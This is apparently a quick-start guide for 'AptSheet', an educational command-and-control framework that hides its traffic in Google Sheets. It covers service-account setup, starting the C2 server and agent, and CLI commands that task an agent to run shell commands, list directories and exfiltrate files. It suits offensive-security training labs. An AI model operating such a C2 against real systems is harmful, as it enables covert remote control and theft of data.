# AptSheet Quick Start

Get up and running in 10 minutes.

## Prerequisites

- Python 3.8+
- Google account
- Terminal access

## Step 1: Install Dependencies (1 min)

```bash
pip install gspread google-auth google-api-python-client psutil
```

Or:
```bash
pip install -r requirements.txt
```

## Step 2: Google Cloud Setup (5 min)

### Create Service Accounts

1. Go to https://console.cloud.google.com/
2. Create new project: "aptsheet-demo"
3. Enable "Google Sheets API"
4. Go to "IAM & Admin" → "Service Accounts"
5. Create TWO service accounts:
   - Name: `aptsheet-agent`
   - Name: `aptsheet-c2`
6. For each, click "Add Key" → "Create New Key" → JSON
7. Save as:
   - `keys/agent_service_account.json`
   - `keys/c2_service_account.json`

### Create Master Sheet

1. Go to https://sheets.google.com/
2. Create new sheet: "AptSheet Master"
3. Copy Sheet ID from URL (the long alphanumeric string)
4. Share with BOTH service account emails (found in JSON files)
   - Give "Editor" access to both

## Step 3: Configure (1 min)

Edit `common/config.py`:

```python
MASTER_SHEET_ID = 'your-sheet-id-here'  # Paste the ID from Step 2
```

## Step 4: Test (3 min)

### Terminal 1 - Start C2 Server

```bash
python server/server.py
```

You should see:
```
============================================================
    AptSheet C2 Server - Educational Framework
============================================================
[*] Master Sheet ID: ...
[*] Monitoring for agents...
```

### Terminal 2 - Run Agent

```bash
python agent/agent.py
```

First run will:
- Auto-register with C2
- Create dedicated Google Sheet
- Start polling for tasks

You should see C2 server detect the new agent!

### Terminal 3 - Use CLI

```bash
# List agents
python server/cli.py list

# Get agent ID from output, then task it
python server/cli.py task <agent_id> sysinfo

# Wait ~10 seconds, then retrieve results
python server/cli.py retrieve

# View reconstructed files
python server/cli.py files
```

## Common Commands

### Agent Commands

```bash
# Run as daemon
python agent/agent.py

# Run single command
python agent/agent.py --once sysinfo

# Clean up registration
python agent/agent.py --unregister
```

### C2 CLI Commands

```bash
# List all agents
python server/cli.py list

# Show agent details
python server/cli.py show <agent_id>

# Task agent to download file
python server/cli.py task <agent_id> download /path/to/file

# Task agent to run command
python server/cli.py task <agent_id> shell "whoami"

# Get system info
python server/cli.py task <agent_id> sysinfo

# List directory
python server/cli.py task <agent_id> ls /home

# Retrieve all exfiltrated files
python server/cli.py retrieve

# List reconstructed files
python server/cli.py files
```

## Quick Test Workflow

```bash
# 1. Create test file
echo "Secret data" > /tmp/secret.txt

# 2. Start C2 server (Terminal 1)
python server/server.py

# 3. Run agent (Terminal 2)
python agent/agent.py

# 4. Task agent to exfiltrate (Terminal 3)
python server/cli.py list  # Get agent ID
python server/cli.py task <agent_id> download /tmp/secret.txt

# 5. Wait ~30 seconds, check C2 server output
#    It will automatically reconstruct the file

# 6. Verify
ls reconstructed/
cat reconstructed/<agent_id>_*
```

## Troubleshooting

### "No module named gspread"
```bash
pip install gspread google-auth
```

### "Permission denied" on credentials
```bash
chmod 600 keys/*.json
```

### "Sheet not found"
- Verify Sheet ID in `common/config.py`
- Share sheet with service account emails
- Check service account emails in JSON files

### Agent won't register
- Check `MASTER_SHEET_ID` in `common/config.py`
- Verify agent credentials path
- Check master sheet has Editor access for agent service account

### C2 can't see agents
- Verify C2 credentials path
- Check C2 service account has access to master sheet
- Restart C2 server

## Next Steps

- Read [ARCHITECTURE.md](ARCHITECTURE.md) for design details
- See [SETUP.md](SETUP.md) for complete configuration options
- Check [README.md](README.md) for project overview

## Security Reminder

⚠️ This is an **educational project** for learning offensive security techniques.

- Only use in authorized test environments
- Never deploy on systems without permission
- Keep credentials secure
- Follow responsible disclosure practices
